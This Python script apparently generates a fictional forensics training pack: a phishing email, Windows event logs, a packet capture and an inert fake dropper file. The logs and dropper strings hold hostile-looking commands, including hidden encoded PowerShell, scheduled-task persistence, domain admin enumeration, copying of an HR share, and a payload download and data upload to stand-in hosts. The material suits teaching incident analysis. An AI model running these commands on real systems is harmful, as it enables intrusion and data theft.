#!/usr/bin/env python3
"""Creates the Project 3 evidence pack (all fictional): phish3.eml, events3.jsonl, network3.pcap, dropper3.bin"""
# Usage: python3 make_project3.py
import json, random, base64, logging
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
from email.message import EmailMessage
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap
random.seed(21)

# ---------------- 1. phishing email ----------------
m = EmailMessage()
m["Return-Path"] = "<bounce@bulkmail-q7.example>"
m["From"] = '"HR Payroll" <hr@invoice-portal-update.example>'
m["Reply-To"] = "hr-help@freemail-box.example"
m["To"] = "ravi.k@acme.example"
m["Subject"] = "Action required: salary revision letter - verify today"
m["Date"] = "Tue, 27 Oct 2026 09:02:11 +0000"
m["Message-ID"] = "<91ab@bulkmail-q7.example>"
m["Authentication-Results"] = "mx.acme.example; spf=softfail smtp.mailfrom=bulkmail-q7.example; dkim=none; dmarc=fail header.from=invoice-portal-update.example"
m["Received"] = "from relay.bulkmail-q7.example (unknown [203.0.113.77]) by mx.acme.example with ESMTP; Tue, 27 Oct 2026 09:02:15 +0000"
m.set_content("Please open the attached letter immediately.")
m.add_alternative('<html><body><p>Your revised salary letter is attached. '
  '<a href="http://invoice-portal-update.example/hr/login.php?u=ravi">https://hr.acme.example/letters</a></p></body></html>', subtype="html")
m.add_attachment(b"MZ-FAKE-SAMPLE-project3-harmless", maintype="application", subtype="octet-stream", filename="Salary_Revision.pdf.scr")
open("phish3.eml", "wb").write(bytes(m))

# ---------------- 2. endpoint events (JSON lines) ----------------
ev = []
def add(t, eid, acct, host, **kw):
    e = {"time": f"2026-10-27T{t}Z", "EventID": eid, "Account": acct, "Host": host}; e.update(kw); ev.append(e)
add("08:55:00", 4624, "ravi.k", "WS-022", LogonType=2, SourceIP="-")
add("09:05:12", 4688, "ravi.k", "WS-022", CommandLine="Salary_Revision.pdf.scr", ParentImage="C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE")
add("09:05:40", 4688, "ravi.k", "WS-022", CommandLine="powershell -nop -w hidden -enc SQBFAFgA", ParentImage="C:\\Users\\ravi.k\\AppData\\Local\\Temp\\Salary_Revision.pdf.scr")
add("09:06:10", 4698, "ravi.k", "WS-022", TaskName="\\OneDriveSync", TaskPath="C:\\Users\\ravi.k\\AppData\\Roaming\\upd.exe")
add("09:08:30", 4688, "ravi.k", "WS-022", CommandLine="net group \"Domain Admins\" /domain", ParentImage="C:\\Windows\\System32\\cmd.exe")
add("09:15:02", 4648, "ravi.k", "WS-022", TargetUser="svc_backup", TargetServer="FS-01")
add("09:15:10", 4624, "svc_backup", "FS-01", LogonType=3, SourceIP="10.0.2.45")
add("09:16:30", 4688, "svc_backup", "FS-01", CommandLine="robocopy \\\\FS-01\\HR$ C:\\Users\\Public\\x /E", ParentImage="C:\\Windows\\System32\\cmd.exe")
add("09:18:45", 4688, "svc_backup", "FS-01", CommandLine="7z.exe a -p[REDACTED] C:\\Users\\Public\\hr.7z C:\\Users\\Public\\x", ParentImage="C:\\Windows\\System32\\cmd.exe")
add("09:40:00", 4624, "alice", "WS-010", LogonType=2, SourceIP="-")
open("events3.jsonl", "w").write("".join(json.dumps(e) + "\n" for e in sorted(ev, key=lambda x: x["time"])))

# ---------------- 3. network capture ----------------
pkts = []; T0 = 1793091890.0
def add_p(p, t): p.time = t; pkts.append(p)
def tcp_session(cip, sip, sport, dport, t, c_payload=b"", s_payload=b"", segments=None):
    cs, ss = 1000, 5000; E = lambda p: Ether()/p
    add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="S",seq=cs)), t)
    add_p(E(IP(src=sip,dst=cip)/TCP(sport=dport,dport=sport,flags="SA",seq=ss,ack=cs+1)), t+.01)
    add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="A",seq=cs+1,ack=ss+1)), t+.02)
    cs += 1; ss += 1
    chunks = segments if segments else ([c_payload] if c_payload else [])
    for i, ch in enumerate(chunks):
        add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="PA",seq=cs,ack=ss)/Raw(ch)), t+.03+i*.001); cs += len(ch)
    if chunks: add_p(E(IP(src=sip,dst=cip)/TCP(sport=dport,dport=sport,flags="A",seq=ss,ack=cs)), t+.2)
    if s_payload:
        add_p(E(IP(src=sip,dst=cip)/TCP(sport=dport,dport=sport,flags="PA",seq=ss,ack=cs)/Raw(s_payload)), t+.25); ss += len(s_payload)
        add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="A",seq=cs,ack=ss)), t+.26)
    add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="FA",seq=cs,ack=ss)), t+.3)
    add_p(E(IP(src=sip,dst=cip)/TCP(sport=dport,dport=sport,flags="FA",seq=ss,ack=cs+1)), t+.31)
    add_p(E(IP(src=cip,dst=sip)/TCP(sport=sport,dport=dport,flags="A",seq=cs+1,ack=ss+1)), t+.32)
def dns_lookup(client, qname, answer, t):
    sp = random.randint(40000, 60000)
    add_p(Ether()/IP(src=client,dst="10.0.2.1")/UDP(sport=sp,dport=53)/DNS(rd=1,qd=DNSQR(qname=qname)), t)
    add_p(Ether()/IP(src="10.0.2.1",dst=client)/UDP(sport=53,dport=sp)/DNS(id=0,qr=1,qd=DNSQR(qname=qname),an=DNSRR(rrname=qname,rdata=answer)), t+.02)
WS = "10.0.2.45"
dns_lookup(WS, "invoice-portal-update.example", "192.0.2.150", T0+5)
tcp_session(WS, "192.0.2.150", 51001, 80, T0+5.2, b"GET /hr/login.php?u=ravi HTTP/1.1\r\nHost: invoice-portal-update.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n", b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
dns_lookup(WS, "cdn-sync-files.example", "192.0.2.160", T0+40)
tcp_session(WS, "192.0.2.160", 51002, 80, T0+40.2, b"GET /upd.bin HTTP/1.1\r\nHost: cdn-sync-files.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n", b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\n\r\nMZ\x90\x00")
for i in range(10):
    tcp_session(WS, "198.51.100.99", 52000+i, 443, T0+90+30*i, b"\x16\x03\x01\x00\x05hello", b"\x17\x03\x03\x00\x02ok")
big = [bytes(random.getrandbits(8) for _ in range(1400)) for _ in range(40)]
big[0] = b"POST /upload HTTP/1.1\r\nHost: 198.51.100.99\r\nContent-Length: 56000\r\n\r\n" + big[0][:1200]
tcp_session(WS, "198.51.100.99", 53000, 80, T0+1500, segments=big, s_payload=b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n")
dns_lookup("10.0.2.20", "news.example", "192.0.2.80", T0+30)
tcp_session("10.0.2.20", "192.0.2.80", 53001, 80, T0+30.2, b"GET / HTTP/1.1\r\nHost: news.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n", b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
pkts.sort(key=lambda p: p.time); wrpcap("network3.pcap", pkts)

# ---------------- 4. practice 'malware' sample ----------------
hdr = b"MZ" + b"\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 46
strs = [b"http://cdn-sync-files.example/upd.bin", b"198.51.100.99", b"powershell -nop -w hidden -enc",
  b"schtasks /create /tn OneDriveSync /tr %APPDATA%\\upd.exe", b"net group \"Domain Admins\" /domain",
  b"robocopy \\\\FS-01\\HR$", b"7z.exe a -p", b"VirtualAlloc", b"WriteProcessMemory", b"CreateRemoteThread",
  b"URLDownloadToFileA", b"InternetOpenUrlA", b"IsDebuggerPresent", b"KERNEL32.dll", b"WININET.dll"]
packed = bytes(random.getrandbits(8) for _ in range(2048))
open("dropper3.bin", "wb").write(hdr + b"This program cannot be run in DOS mode.\r\n$\x00" + b"\x00".join(strs) + b"\x00" * 600 + packed)
print("Created: phish3.eml  events3.jsonl  network3.pcap  dropper3.bin")
